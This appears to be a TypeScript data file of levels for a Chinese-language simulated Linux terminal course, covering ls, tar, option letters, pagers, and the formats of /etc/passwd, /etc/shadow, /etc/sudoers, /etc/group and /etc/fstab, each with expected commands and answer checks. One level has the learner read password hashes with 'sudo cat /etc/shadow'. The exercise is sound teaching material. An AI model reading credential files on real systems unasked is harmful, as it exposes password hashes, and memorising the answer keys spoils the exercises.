  // 前面 42 关是「把事做对」，这四关是「把工具用熟」：
  // 同一个文件在 -l / -lh 下是两副面孔，同一个字母在不同命令里是两种意思，
  // 分页器的键盘和 shell 的键盘完全是两套东西。
  { id: 43, title: "ls 的三副眼镜", subtitle: "📊 季度报表要交给财务，你先把 ~/reports 翻一遍。同一个目录，多打一个字母就换一张脸：-a 把藏起来的文件揪出来，-l 把大小换成精确字节，-h 再换成人眼能读的单位。三副眼镜，三种真相 —— 少戴哪一副都会看漏。", difficulty: 2, icon: "👓", steps: [
    { id: "cd-reports", title: "第一步：站进报表目录", prompt: "报表都在家目录下的 reports 里，先站进去，后面几条就不用每次写全路径了。", check: "提示符前面的路径变成 /home/student/reports", hint: "cd ~/reports", command: "cd ~/reports", action: "cd", outcome: { kind: "cwd" as const, path: "~/reports" } },
    { id: "ls-plain", title: "第二步：第一副眼镜 —— 默认的 ls", prompt: "先按最平常的方式列一遍目录。记住你现在看到的这几个名字，等下会有东西冒出来。", check: "只列出 5 个名字，点开头的文件一个都看不见", hint: "ls", command: "ls", action: "ls", outcome: { kind: "output" as const, contains: ["sales-2026Q3.csv", "cost-2026Q3.csv", "notes.txt"], notContains: [".env", ".backup.swp"] } },
    { id: "ls-all", title: "第三步：第二副眼镜 —— -a 把藏起来的揪出来", prompt: "这个目录里其实还躺着两个文件，被 ls 藏起来了。加上 -a 再看一遍，把不该出现在报表目录里的东西找出来。", check: "多出 .env 和 .backup.swp；点开头只是「默认不显示」，不是加密也不是上锁", hint: "ls -a", command: "ls -a", action: "ls", outcome: { kind: "output" as const, contains: [".env", ".backup.swp"] } },
    { id: "ls-long", title: "第四步：第三副眼镜 —— -l 给的是精确字节", prompt: "财务问那个数据库快照到底多大。用 -l 看细节 —— 先记住你看到的这个数字。", check: "db-dump.sql 的大小是 1932735283，权限位是 -rw-r-----（只有属主能读能写）", hint: "ls -l", command: "ls -l", action: "ls-long", outcome: { kind: "output" as const, contains: ["1932735283", "-rw-r-----"], notContains: "1.8G" } },
    { id: "ls-human", title: "第五步：给同一副眼镜换上 -h", prompt: "1932735283 这个数字没法念给财务听。加上 -h 再看一遍同一个目录：文件一个没变，只是大小换了一种写法。", check: "同一个 db-dump.sql 显示成 1.8G，压缩包显示成 640.0M；字节数一个都看不到了", hint: "ls -lh", command: "ls -lh", action: "ls-long", outcome: { kind: "output" as const, contains: ["1.8G", "640.0M"], notContains: "1932735283" } },
    { id: "ls-all-human", title: "第六步：三副眼镜一起戴", prompt: "最后一遍：把「显示隐藏文件」和「人读的大小」两个开关叠在一起用（-a 和 -h 可以并进同一串）。以后巡检机器，这一条基本就是你的默认视角。", check: "隐藏文件和人读大小同时出现：既能看到 .env 和 .backup.swp，也能看到 1.8G", hint: "ls -lah", command: "ls -lah", action: "ls-long", outcome: { kind: "output" as const, contains: [".env", ".backup.swp", "1.8G"] } },
  ]},
  { id: 44, title: "打包四件套 -c -v -f -z", subtitle: "📦 上线要交一个部署包：~/deploy 里有一个 3.4M 的应用日志、一份配置、一个启动脚本。你要把它们打成一个包、看一眼里面装了什么、再压一压看看能小多少，最后解到一个临时目录里验货。tar 的短选项能合并也能拆开写，四个字母各管一件事。", difficulty: 3, icon: "📦", steps: [
    { id: "cd-deploy", title: "第一步：站进部署目录", prompt: "部署文件都在家目录下的 deploy 里，先站进去。", check: "提示符前面变成 /home/student/deploy", hint: "cd ~/deploy", command: "cd ~/deploy", action: "cd", outcome: { kind: "cwd" as const, path: "~/deploy" } },
    { id: "tar-create", title: "第二步：-c 打包 + -f 指定包名", prompt: "把 app.log、config.yml、start.sh 三个文件打成 backup.tar。打包用的开关是 -c，包名要跟在 -f 后面 —— 这两个字母是打包的最小配置。", check: "命令一句话都不回，但 ls 里多出一个 backup.tar —— 打包成功是安静的", hint: "tar -cf backup.tar app.log config.yml start.sh", command: "tar -cf backup.tar app.log config.yml start.sh", action: "tar-create", outcome: { kind: "file" as const, path: "deploy/backup.tar" } },
    { id: "tar-verbose", title: "第三步：-v 让打包说话", prompt: "第二个包叫 verbose.tar，三个成员还是那三个，但这次额外加上 -v。仔细看终端 —— 多出来的就是 -v 干的事。", check: "app.log、config.yml、start.sh 三个名字被一条条念出来；没有 -v 的打包是全程静默的", hint: "tar -cvf verbose.tar app.log config.yml start.sh", command: "tar -cvf verbose.tar app.log config.yml start.sh", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file" as const, path: "deploy/verbose.tar" }, { kind: "output" as const, contains: ["app.log", "config.yml", "start.sh"] }] } },
    { id: "tar-size-plain", title: "第四步：先看清楚 —— tar 不压缩", prompt: "两个包都在了，用 -lh 比一下大小。3.4M 的日志打出来还是 3.4M —— 这不是失败，tar 本来就只做「拼接」，不做「压缩」。", check: "backup.tar 和 verbose.tar 一样大（都是 3.4M）", hint: "ls -lh backup.tar verbose.tar", command: "ls -lh backup.tar verbose.tar", action: "ls-long", outcome: { kind: "output" as const, contains: ["backup.tar", "verbose.tar", "3.4M"] } },
    { id: "tar-gzip", title: "第五步：-z 再压一层", prompt: "把三个文件打成 backup.tar.gz（只在包名里写 .gz 是不够的，要靠 -z 真的去压缩）。", check: "命令静默；ls 里出现 backup.tar.gz", hint: "tar -zcf backup.tar.gz app.log config.yml start.sh", command: "tar -zcf backup.tar.gz app.log config.yml start.sh", action: "tar-create", outcome: { kind: "file" as const, path: "deploy/backup.tar.gz" } },
    { id: "tar-size-gzip", title: "第六步：把两个包摆在一起看差价", prompt: "同一个目录、同一批文件，一个不压一个压。把两个包一起列出来，亲眼看一下 -z 省了多少。", check: "同一个 3.4M 的日志：backup.tar 是 3.4M，backup.tar.gz 只有 1.1M", hint: "ls -lh backup.tar backup.tar.gz", command: "ls -lh backup.tar backup.tar.gz", action: "ls-long", outcome: { kind: "output" as const, contains: ["3.4M", "1.1M"] } },
    { id: "tar-list", title: "第七步：-t 先看包里装了什么", prompt: "交包之前要验货。列出 backup.tar.gz 里的成员清单 —— 注意只列名字、不解包，当前目录不会多出任何文件。", check: "输出正好三行：app.log、config.yml、start.sh", hint: "tar -tzf backup.tar.gz", command: "tar -tzf backup.tar.gz", action: "tar-list", outcome: { kind: "output" as const, contains: ["app.log", "config.yml", "start.sh"], lines: 3 } },
    { id: "mkdir-restore", title: "第八步：给解包找个落点", prompt: "解包千万不要在部署目录里就地开箱（会把当前目录铺满）。先建一个临时目录 /tmp/restore。", check: "命令静默；ls -d /tmp/restore 能确认它建好了", hint: "mkdir -p /tmp/restore", command: "mkdir -p /tmp/restore", action: "mkdir", outcome: { kind: "dir" as const, path: "/tmp/restore" } },
    { id: "tar-extract", title: "第九步：-x 解包 + -C 指定落点", prompt: "把 backup.tar.gz 解到 /tmp/restore 里去。解包用 -x，换目录用 -C（大写 C，后面跟目标目录）。", check: "三个文件都出现在 /tmp/restore 里，而当前目录一个文件都没多（ls 一下就知道）", hint: "tar -xzf backup.tar.gz -C /tmp/restore", command: "tar -xzf backup.tar.gz -C /tmp/restore", action: "tar-extract", outcome: { kind: "all" as const, of: [{ kind: "file" as const, path: "/tmp/restore/app.log" }, { kind: "file" as const, path: "/tmp/restore/config.yml" }, { kind: "file" as const, path: "/tmp/restore/start.sh" }] } },
  ]},
  { id: 45, title: "一个字母，两副面孔", subtitle: "🔤 同一个 -l、同一个 -c、同一个 -v、同一个 -f，放在不同命令后面说的完全不是一件事。今晚这四个字母各过两遍：一遍数行数、一遍数字节，一遍反选、一遍念出过程，一遍跟随、一遍强制闭嘴。搞混它们的代价，就是把「看日志」看成「删日志」。", difficulty: 4, icon: "🔤", steps: [
    { id: "cd-letters", title: "第一步：站进日志目录", prompt: "今天的日志都在家目录下的 letters 里，先站进去。", check: "提示符前面变成 /home/student/letters", hint: "cd ~/letters", command: "cd ~/letters", action: "cd", outcome: { kind: "cwd" as const, path: "~/letters" } },
    { id: "wc-lines", title: "第二步：-l 的第一副面孔 —— 数行数", prompt: "先数一下 app.log 有多少行。这里用的命令是 wc，它专门做统计。", check: "输出 200 app.log —— 在 wc 后面，-l 是 lines（行数）", hint: "wc -l app.log", command: "wc -l app.log", action: "wc", outcome: { kind: "output" as const, contains: "200 app.log" } },
    { id: "wc-bytes", title: "第三步：-c 的第一副面孔 —— 数字节", prompt: "同一个文件，这次要它的大小。注意大小和行数完全是两个数量级。", check: "输出 11045 app.log —— 在 wc 后面，-c 是 bytes（字节数）", hint: "wc -c app.log", command: "wc -c app.log", action: "wc", outcome: { kind: "output" as const, contains: "11045 app.log", notContains: "200 app.log" } },
    { id: "grep-count", title: "第四步：-c 的第二副面孔 —— 在 grep 里是「数个数」", prompt: "日志里到底有多少行 ERROR？这次用 grep，但让它别把整行都吐出来，只要一个数字。", check: "输出只有一行、就是 22 —— 在 grep 后面，-c 是 count（命中的行数），不是字节数", hint: "grep -c ERROR app.log", command: "grep -c ERROR app.log", action: "grep", outcome: { kind: "output" as const, contains: "22", exact: true, lines: 1 } },
    { id: "grep-files", title: "第五步：-l 的第二副面孔 —— 在 grep 里是「只报文件名」", prompt: "目录里有两个 .log。别打印内容，只告诉我哪几个文件里有 ERROR —— 这种时候要的是文件名清单。", check: "输出正好两行、都是文件名：app.log 和 error.log，一行日志内容都没有", hint: "grep -l ERROR *.log", command: "grep -l ERROR *.log", action: "grep", outcome: { kind: "output" as const, contains: ["app.log", "error.log"], lines: 2 } },
    { id: "grep-invert", title: "第六步：-v 的第一副面孔 —— 在 grep 里是「反选」", prompt: "app.log 里绝大多数都是 INFO 的流水账。把它们全剔掉，只看不正常的那部分。", check: "ERROR 和 WARN 的行都还在，INFO 的行一行都不剩 —— 在 grep 后面 -v 是 invert（反选）", hint: "grep -v INFO app.log", command: "grep -v INFO app.log", action: "grep-v", outcome: { kind: "output" as const, contains: ["ERROR", "WARN"], notContains: "INFO" } },
    { id: "tail-follow", title: "第七步：-f 的第一副面孔 —— 跟随", prompt: "nginx 的访问日志还在被写入。用 tail 看它的末尾并且「挂住」不放 —— 真机上这样挂着的窗口，新日志会一条条滚出来。", check: "先打出日志末尾，接着是跟随模式的提示（这一屏就是它在告诉你：我还没退出，Ctrl+C 才回来）", hint: "tail -f /var/log/nginx/access.log", command: "tail -f /var/log/nginx/access.log", action: "tail", outcome: { kind: "output" as const, contains: ["worker process ready", "tail -f is a simulation"] } },
    { id: "rm-force", title: "第八步：-f 的第二副面孔 —— 强制闭嘴", prompt: "再去删一个本来就不存在的文件 ghost.txt。要求：删完终端要「一句话都不回」，也不能有任何报错。（提示：这条命令得带上一个字母，去掉它 rm 会立刻报错。）", check: "终端一句话都不回、没有一个 error —— 这个安静是 -f（force）买来的。去掉 -f 再敲一次，rm 会立刻报 No such file or directory", hint: "rm -f ~/letters/ghost.txt", command: "rm -f ~/letters/ghost.txt", action: "rm" },
    { id: "cp-verbose", title: "第九步：-v 的第二副面孔 —— 在 cp 里是「念出过程」", prompt: "把 app.log 复制一份到 /tmp/app-copy.log。复制本身是静默的，这次要它把「从哪到哪」念一遍。", check: "多出一行 'app.log' -> '/tmp/app-copy.log'，并且 /tmp/app-copy.log 真的存在 —— 在 cp 后面 -v 是 verbose（说细节）", hint: "cp -v app.log /tmp/app-copy.log", command: "cp -v app.log /tmp/app-copy.log", action: "cp", outcome: { kind: "all" as const, of: [{ kind: "file" as const, path: "/tmp/app-copy.log" }, { kind: "output" as const, contains: "'app.log' -> '/tmp/app-copy.log'" }] } },
  ]},
  { id: 46, title: "分页器：less / more 的快捷键", subtitle: "📖 400 行的应用日志，cat 一下刷屏几千行等于什么都没看。分页器的键盘是另一套语言：不用敲回车、不用输命令，一个字母就是一个动作。这一关把 less 的键一个个按过来，再用 more 做对照 —— 你会亲眼看到老式分页器为什么被淘汰。", difficulty: 3, icon: "📖", steps: [
    { id: "open-less", title: "第一步：用 less 打开日志", prompt: "打开 /var/log/app.log。打开之后键盘就交给 less 了 —— 不用敲回车，直接按键就是命令。", check: "只打出一屏 20 行，底部是一个冒号 :（意思是「下面还有内容」）。文件其实有 400 行", hint: "less /var/log/app.log", command: "less /var/log/app.log", action: "less", outcome: { kind: "all" as const, of: [{ kind: "pager" as const, cmd: "less" as const, opened: "app.log" }, { kind: "output" as const, contains: "2026-09-11 03:00:01", notContains: ["(END)", "attempt"] }] } },
    { id: "less-page-down", title: "第二步：空格 = 下一页", prompt: "往下翻一屏。分页器里按空格不需要回车，按下去屏幕立刻换。", check: "屏幕再往下走 20 行，底部还是冒号 —— 空格（f、PgDn 也一样）是「翻一页」", hint: "直接按空格（或 f / PgDn）", command: "less", action: "pager", pagerKeys: [" "] , outcome: { kind: "pager" as const, pagedDown: 1 } },
    { id: "less-page-up", title: "第三步：b = 往回翻一屏", prompt: "翻过头了不用退出重来。按 b 往回翻一屏，回到开头那 20 行。", check: "回到第 1 行开始的那一屏 —— b 是 back（往回一页）", hint: "直接按 b（或 PgUp）", command: "less", action: "pager", pagerKeys: ["b"], outcome: { kind: "pager" as const, pagedUp: 1 } },
    { id: "less-end", title: "第四步：G = 直接跳到文件末尾", prompt: "400 行的文件要翻到底得按 20 次空格。换个办法：一个键跳到最后一行。", check: "直接跳到第 400 行，底部变成 (END) —— 大写 G 是「跳」不是「翻」", hint: "直接按大写 G（或 End）", command: "less", action: "pager", pagerKeys: ["G"], outcome: { kind: "all" as const, of: [{ kind: "pager" as const, jumpedEnd: true }, { kind: "output" as const, contains: "(END)" }] } },
    { id: "less-top", title: "第五步：g = 一键回到开头", prompt: "再从末尾蹦回第一行。小写 g 和大写 G 是一对：一个回顶、一个到底。", check: "回到第 1 行那一屏，底部是冒号 —— 记法：小写 g 是「ground（地面）」，大写 G 是「Go to the end」", hint: "直接按小写 g（或 Home）", command: "less", action: "pager", pagerKeys: ["g"], outcome: { kind: "all" as const, of: [{ kind: "pager" as const, jumpedTop: true }, { kind: "output" as const, contains: "2026-09-11 03:00:01", notContains: "(END)" }] } },
    { id: "less-search", title: "第六步：/ 在分页器里搜索", prompt: "日志里有几处 ERROR。不用退出分页器去 grep —— 按 / 然后输入要找的内容、回车，它自己跳到第一处。", check: "画面直接跳到 ERROR upstream timeout 那一行（第 40 行）—— / 是分页器自带的搜索", hint: "按 / 输入 ERROR 再回车（Esc 取消）", command: "less", action: "pager", pagerKeys: ["/ERROR"], outcome: { kind: "all" as const, of: [{ kind: "pager" as const, searched: "ERROR" }, { kind: "output" as const, contains: "ERROR upstream timeout" }] } },
    { id: "less-next", title: "第七步：n = 下一处命中", prompt: "同一处命中看完了，往后找第二处。", check: "跳到第 80 行那处 ERROR —— n 是「下一个」（大写 N 是上一个）", hint: "直接按 n", command: "less", action: "pager", pagerKeys: ["n"], outcome: { kind: "pager" as const, nextMatch: 1 } },
    { id: "less-help", title: "第八步：h —— 记不住键就按它", prompt: "less 自带一张键表。不管在文件哪一行，按一下就能调出来，不用退出、不用去查文档。", check: "屏幕上打出以 Recognized commands (less) 开头的键表；看完接着按空格继续看日志（键表只是插进来的一屏）", hint: "直接按 h（或 ?）", command: "less", action: "pager", pagerKeys: ["h"], outcome: { kind: "output" as const, contains: "Recognized commands (less)" } },
    { id: "less-quit", title: "第九步：q = 退出，回到 shell", prompt: "看完了，退回 shell。注意：在 less 里按 Ctrl+C 是没用的（真机行为就是这样），得按字母 q。", check: "回到 student@ops-lab:~$ 提示符 —— q 是 quit", hint: "直接按 q", command: "less", action: "pager", pagerKeys: ["q"], outcome: { kind: "pager" as const, exited: true } },
    { id: "open-more", title: "第十步：换成 more 再开一次", prompt: "同样一个文件，这次用更老的 more 打开。先看底部提示长得一样不一样。", check: "底部是 --More--(5%) 而不是冒号 —— 老式分页器的提示就这样（百分比 = 你已经看到了多少）", hint: "more /var/log/app.log", command: "more /var/log/app.log", action: "less", outcome: { kind: "all" as const, of: [{ kind: "pager" as const, cmd: "more" as const, opened: "app.log" }, { kind: "output" as const, contains: ["--More--", "2026-09-11 03:00:01"] }] } },
    { id: "more-no-k", title: "第十一步：在 more 里按 k —— 什么都不会发生", prompt: "试着往回走一行，按 k。（less 里这个键是好用的，你以为 more 也一样。）", check: "屏幕一动不动、一个字都没多 —— more 根本不认 k（真机是响一声铃、画面不变）。这不是坏了，是这套老工具没有这个功能", hint: "直接按 k，然后观察屏幕", command: "more", action: "pager", pagerKeys: ["k"], outcome: { kind: "pager" as const, cmd: "more" as const, ignored: "k" } },
    { id: "more-page", title: "第十二步：more 里能用的还是空格", prompt: "继续往下看。more 认得住的键里，最顺手的还是空格。", check: "提示变成 --More--(10%)，往下翻了一屏", hint: "直接按空格（或 z）", command: "more", action: "pager", pagerKeys: [" "], outcome: { kind: "pager" as const, cmd: "more" as const, pagedDown: 1 } },
    { id: "more-quit", title: "第十三步：退出，收工", prompt: "也按 q 退出。两个分页器都过了一遍，记住结论就行：能用 less 就别用 more。", check: "回到 student@ops-lab:~$ 提示符", hint: "直接按 q", command: "more", action: "pager", pagerKeys: ["q"], outcome: { kind: "pager" as const, cmd: "more" as const, exited: true } },
  ]},

  // ── Phase 10: 关键配置文件的格式与含义 (47-53) ──
  // 前面 46 关练的是「拿命令干活」，这七关练的是「读懂文件本身」：
  // 每一列是什么、权限为什么这么设、哪个字段决定了什么行为。
  // 载体全是模拟世界里真实存在的文件，念到的每一列都能当场 cat / grep 验一遍。
  { id: 47, title: "/etc/passwd：七列组成的一张身份证", subtitle: "🪪 系统问「这个用户是谁」的时候，答案就写在 /etc/passwd 的某一行里 —— 七段用冒号隔开，从用户名一路排到登录 shell。每一段都是一个决定：UID 是几决定他能不能为所欲为，最后一段决定他登不登得进来。这一关把七个字段逐个念过去，再把那个「存在但不能登录」的账号挑出来。", difficulty: 2, icon: "🪪", steps: [
    { id: "read-passwd", title: "第一步：把身份表整份读出来", prompt: "这台机器上所有账号都记在 /etc/passwd 里，先整份看一遍 —— 数一数每一行被冒号切成了几段。", check: "三行，每行都是七段：root:x:0:0:root:/root:/bin/bash 这样", hint: "cat /etc/passwd", command: "cat /etc/passwd", action: "cat", outcome: { kind: "output" as const, contains: ["root:x:0:0:root:/root:/bin/bash", "student:x:1000:1000:Student:/home/student:/bin/bash", "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin"] } },
    { id: "grep-self", title: "第二步：找到你自己那一行", prompt: "三行里有一行是你自己。把它挑出来 —— 后面几步都盯着它看。", check: "student:x:1000:1000:Student:/home/student:/bin/bash", hint: "grep student /etc/passwd", command: "grep student /etc/passwd", action: "grep", outcome: { kind: "output" as const, contains: "1000:1000:Student" } },
    { id: "cut-columns", title: "第三步：只留真正要看的四列", prompt: "七段里天天要看的是四个：用户名、UID、家目录、登录 shell。用 cut 把这一行瘦下来 —— 用 -d 告诉它分隔符是冒号，用 -f 指定只要第 1、3、6、7 列。", check: "输出 student:1000:/home/student:/bin/bash —— 密码占位和第 4、5 列（GID、描述）被切掉了", hint: "cut -d: -f1,3,6,7 /etc/passwd", command: "cut -d: -f1,3,6,7 /etc/passwd", action: "cut", outcome: { kind: "output" as const, contains: ["student:1000:/home/student:/bin/bash", "www-data:33:/var/www:/usr/sbin/nologin"] } },
    { id: "uid-zero", title: "第四步：UID 是 0 的只有一个人", prompt: "身份的真正依据是第三列那个数字：0 就是超级用户（叫什么名字都无所谓）。把第三列和第四列都是 0 的那行找出来。", check: "只有 root 那一行：root:x:0:0:... —— 所以 uid 才是「谁说了算」的依据", hint: "grep ':0:0:' /etc/passwd", command: "grep ':0:0:' /etc/passwd", action: "grep", outcome: { kind: "output" as const, contains: "root:x:0:0:root", lines: 1 } },
    { id: "nologin", title: "第五步：为什么 www-data 登不进来", prompt: "第三个账号也存在，但它的最后一段不是 shell。把那一行找出来，看看它写的是什么。", check: "www-data 的最后一段是 /usr/sbin/nologin —— 一个专门用来「拒绝登录」的程序，这就是「账号存在但没人能登」的标准做法", hint: "grep nologin /etc/passwd", command: "grep nologin /etc/passwd", action: "grep", outcome: { kind: "output" as const, contains: "/usr/sbin/nologin" } },
    { id: "passwd-perm", title: "第六步：密码为什么不敢放在这儿", prompt: "看一眼这个文件的权限位 —— 它是全机器最公开的文件之一。再看第二列，只有一个字母。想清楚这一对矛盾，下一关就有答案了。", check: "-rw-r--r-- 所有人可读，所以真正的密码哈希根本不在这个文件里；第二列那个 x 只是个占位符，指向 /etc/shadow", hint: "ls -l /etc/passwd", command: "ls -l /etc/passwd", action: "ls-long", outcome: { kind: "output" as const, contains: "-rw-r--r--", notContains: "shadow" } },
  ]},
  { id: 48, title: "/etc/shadow 与 /etc/sudoers：两个锁着的文件", subtitle: "🔒 上一关末尾留了个钩子：密码哈希不在 /etc/passwd 里。它和 sudo 的规则一起躲在两个「锁着」的文件里 —— 640 的 /etc/shadow、440 的 /etc/sudoers。这一关的规矩只有一条：先看清权限位，再决定要不要 sudo。", difficulty: 3, icon: "🔒", steps: [
    { id: "three-perms", title: "第一步：三个文件并排看权限位", prompt: "上一关那个 x 指向哪里，一看就知道。把 /etc/passwd、/etc/shadow、/etc/sudoers 三个文件一起列出来，比较它们开头的十个字符。", check: "passwd 是 -rw-r--r--（大家都能读）、shadow 是 -rw-r-----（只有 root 和 root 组）、sudoers 是 -r--r-----（连 root 都只读，写之前必须先改权限或者用 sudo 的写模式）", hint: "ls -l /etc/passwd /etc/shadow /etc/sudoers", command: "ls -l /etc/passwd /etc/shadow /etc/sudoers", action: "ls-long", outcome: { kind: "output" as const, contains: ["-rw-r--r--", "-rw-r-----", "-r--r-----", "passwd", "shadow", "sudoers"] } },
    { id: "shadow-denied", title: "第二步：先撞一次墙", prompt: "直接用 cat 去读 shadow。这一步就是要让你亲眼看到「权限不够」长什么样 —— 这不是命令写错了，是它故意不让普通用户看。", check: "cat: /etc/shadow: Permission denied —— 报的是权限，不是「文件不存在」，两者要分得清", hint: "cat /etc/shadow", command: "cat /etc/shadow", action: "cat", expectError: true, outcome: { kind: "output" as const, contains: "Permission denied" } },
    { id: "shadow-sudo", title: "第三步：用 sudo 读哈希", prompt: "同样的命令前面加 sudo，换一个身份来读。读的时候盯住第 2、3、6 列。", check: "第 2 列是密码哈希（$6$ 开头 = SHA-512 算法，* 或 ! 表示这个账号没有可用密码）；第 3 列 19000 是「最后一次改密是 1970 年以来的第 19000 天」；第 6 列 99999 是密码最长能用多少天", hint: "sudo cat /etc/shadow", command: "sudo cat /etc/shadow", action: "cat", outcome: { kind: "output" as const, contains: ["$6$rounds", "19000", "99999"] } },
    { id: "sudoers-line", title: "第四步：sudo 的通行证写在这一行", prompt: "student 为什么能敲 sudo？答案在 /etc/sudoers 里。把带 student 的那一行找出来。", check: "student  ALL=(ALL:ALL) ALL —— 四段读法是「谁 在哪台机器=(可以变成哪个用户:哪个组) 能跑哪些命令」，最后那个 ALL 就是「什么都能跑」", hint: "sudo grep student /etc/sudoers", command: "sudo grep student /etc/sudoers", action: "grep", outcome: { kind: "output" as const, contains: ["student", "ALL=(ALL:ALL) ALL"] } },
    { id: "sudoers-backup", title: "第五步：改这种文件之前先备份", prompt: "sudo 规则写错，最坏的结果是所有人都用不了 sudo。所以行业习惯是动手前先留一份副本 —— 把 sudoers 备份成 sudoers.bak。", check: "命令静默；/etc/sudoers.bak 内容和 /etc/sudoers 一模一样", hint: "sudo cp /etc/sudoers /etc/sudoers.bak", command: "sudo cp /etc/sudoers /etc/sudoers.bak", action: "cp", outcome: { kind: "same" as const, src: "/etc/sudoers", dst: "/etc/sudoers.bak" } },
    { id: "verify-backup", title: "第六步：确认备份是好的", prompt: "备份最怕的是「备份了一个空文件还以为是好的」。在副本里也找一遍那两行 ALL，确认它真的是完整的一份。", check: "两份 ALL=(ALL:ALL) ALL 都在 —— 备份是完整的", hint: "sudo grep ALL /etc/sudoers.bak", command: "sudo grep ALL /etc/sudoers.bak", action: "grep", outcome: { kind: "output" as const, contains: "ALL=(ALL:ALL) ALL" } },
  ]},
  { id: 49, title: "/etc/group：第四个字段才是成员名单", subtitle: "👥 上一关说了 student 能用 sudo，是因为有一行规则写着。可「谁算 sudo 组的人」这件事记在另一个文件里：/etc/group。四段、逗号分隔，第四段才是成员名单。这一关把它和 /etc/passwd 的第 4 列摆在一起，看清「主组」和「附加组」的区别。", difficulty: 3, icon: "👥", steps: [
    { id: "read-group", title: "第一步：整份读一遍组表", prompt: "所有组都记在 /etc/group 里，先整份看一遍 —— 同样是冒号分隔，但这里只有四段。", check: "五行四段：root:x:0: / sudo:x:27:student / www-data:x:33: / student:x:1000:student / developers:x:1500:student", hint: "cat /etc/group", command: "cat /etc/group", action: "cat", outcome: { kind: "output" as const, contains: ["sudo:x:27:student", "developers:x:1500:student", "student:x:1000:student"] } },
    { id: "grep-sudo-group", title: "第二步：sudo 组的成员名单", prompt: "上一关那行规则让你「可以 sudo」，而这一行才是「你属于 sudo 组」。把它找出来。", check: "sudo:x:27:student —— 第一段组名、第三段 GID 27、第四段成员名单里就一个 student", hint: "grep sudo /etc/group", command: "grep sudo /etc/group", action: "grep", outcome: { kind: "output" as const, contains: "sudo:x:27:student" } },
    { id: "id-groups", title: "第三步：看看内核眼里的你到底在哪些组", prompt: "文件里写的是一回事，你自己这个会话实际带着哪些组身份是另一回事。用 id 把「当前这个进程」的身份打出来。", check: "uid=1000(student) 是主身份，groups= 后面那一串是你同时带着的组：1000 自己的主组、27 sudo、1500 developers", hint: "id", command: "id", action: "user-info", outcome: { kind: "output" as const, contains: ["uid=1000(student)", "27(sudo)", "1500(developers)"] } },
    { id: "passwd-gid", title: "第四步：主组记在 passwd 的第 4 列", prompt: "一个用户只可能有一个「主组」，它不在 /etc/group 的成员名单里，而是写在 /etc/passwd 的第 4 列。把用户名和这一列切出来看。", check: "student:1000 和 www-data:33 —— 这两个数字就是它们各自的主组 GID，去 /etc/group 里按第三列对，能找到同号的那一行", hint: "cut -d: -f1,4 /etc/passwd", command: "cut -d: -f1,4 /etc/passwd", action: "cut", outcome: { kind: "output" as const, contains: ["student:1000", "www-data:33"] } },
    { id: "empty-members", title: "第五步：第四段为空是什么意思", prompt: "不是每个组的名单里都有人。把 www-data 那一行单独拎出来看看它的第四段。", check: "www-data:x:33: 最后一段是空的 —— 说明除了它的主组成员，没有任何「额外」加进来的人", hint: "grep www-data /etc/group", command: "grep www-data /etc/group", action: "grep", outcome: { kind: "output" as const, contains: ["www-data:x:33:"], lines: 1 } },
  ]},
  { id: 50, title: "/etc/fstab：六列的开机挂载表", subtitle: "💽 重启之后，机器怎么知道哪块盘挂到哪个目录？答案是一张六列的静态表：/etc/fstab。它和「现在真正挂着的表」是两份不同的东西 —— 一份写意图、一份记事实。这一关把六列逐列念完，再亲手往里加一行，最后拿内核表复核。", difficulty: 4, icon: "💽", steps: [
    { id: "read-fstab", title: "第一步：读那张开机表", prompt: "先把 /etc/fstab 整份读出来。每一行被空白切成六段 —— 设备、挂载点、文件系统类型、挂载选项、dump 标记、自检顺序。", check: "三行正表：/dev/sda1 挂 /、/dev/sdb1 挂 /data、tmpfs 挂 /tmp；每行都是六段", hint: "cat /etc/fstab", command: "cat /etc/fstab", action: "cat", outcome: { kind: "output" as const, contains: ["/dev/sda1", "/dev/sdb1", "tmpfs", "defaults"] } },
    { id: "read-mounts", title: "第二步：再看内核现在真正挂着什么", prompt: "上一步那张是「想要什么」，这张才是「现在是什么」：内核自己维护的实时挂载表。把它也读出来对照一下。", check: "/proc/mounts 里的格式和 fstab 很像，但更啰嗦（挂了哪些选项一目了然）；挂载点、文件系统两边能对上，但行数和内容并不完全相同 —— 因为一个是配置、一个是事实", hint: "cat /proc/mounts", command: "cat /proc/mounts", action: "cat", outcome: { kind: "output" as const, contains: ["rootfs / rootfs rw", "/dev/sdb1 /data ext4 rw", "proc /proc proc"] } },
    { id: "add-line", title: "第三步：亲手往里加一行完整的六列", prompt: "新加了一块数据盘要开机自动挂到 /backup。用 sudo vim 打开 /etc/fstab，按 i 进插入模式，在末尾加一行（六列一个都不能少），Esc 后 :wq 保存。", check: "文件里多出一行：/dev/sdc1 /backup ext4 defaults 0 2", hint: "sudo vim /etc/fstab，插入模式敲：/dev/sdc1 /backup ext4 defaults 0 2", command: "sudo vim /etc/fstab", action: "vim", vimAppend: "/dev/sdc1 /backup ext4 defaults 0 2", outcome: { kind: "file" as const, path: "/etc/fstab", contains: "/dev/sdc1 /backup ext4 defaults 0 2" } },
    { id: "verify-line", title: "第四步：确认这一行六列都在", prompt: "把刚加的那行单独读出来，从左往右数一遍六段，特别看一眼最后两段 —— 那两个数字是新手最容易漏的。", check: "第五列 0 是「dump 备份标记」（早年的 dump 工具用，现在基本都写 0），第六列 2 是「开机自检顺序」：0 不检查、1 留给根分区、2 让其它分区排队", hint: "grep sdc1 /etc/fstab", command: "grep sdc1 /etc/fstab", action: "grep", outcome: { kind: "output" as const, contains: ["/dev/sdc1", "/backup", "ext4", "defaults", "0 2"] } },
    { id: "mount-now", title: "第五步：它现在挂上了吗", prompt: "fstab 改了，但你现在还没重启。看一眼「当前真正挂着的」清单，找找 /backup。", check: "只有 / 和 /data —— 新加的那行还没生效。fstab 是「开机时读的表」，改完要等重启（或手工 mount）才会真的挂上，这就是它和 /proc/mounts 的分工", hint: "mount", command: "mount", action: "mount-list", outcome: { kind: "output" as const, contains: ["/dev/sda1 on / type ext4", "/dev/sdb1 on /data type ext4"], notContains: "/backup" } },
    { id: "reread-fstab", title: "第六步：整份复核一遍", prompt: "最后把整份文件再读一遍，四个挂载点一行行过：它们的第四列都写着 defaults，后面跟着两个数字。", check: "四行六列齐了：第 4 列 defaults 是「用默认选项」的简写（展开就是 rw,suid,dev,exec,auto,nouser,async）；/dev/sdc1 那行的第六列是 2，就是「第二个做自检」", hint: "cat /etc/fstab", command: "cat /etc/fstab", action: "cat", outcome: { kind: "output" as const, contains: ["/dev/sda1", "/dev/sdc1", "tmpfs"] } },
  ]},
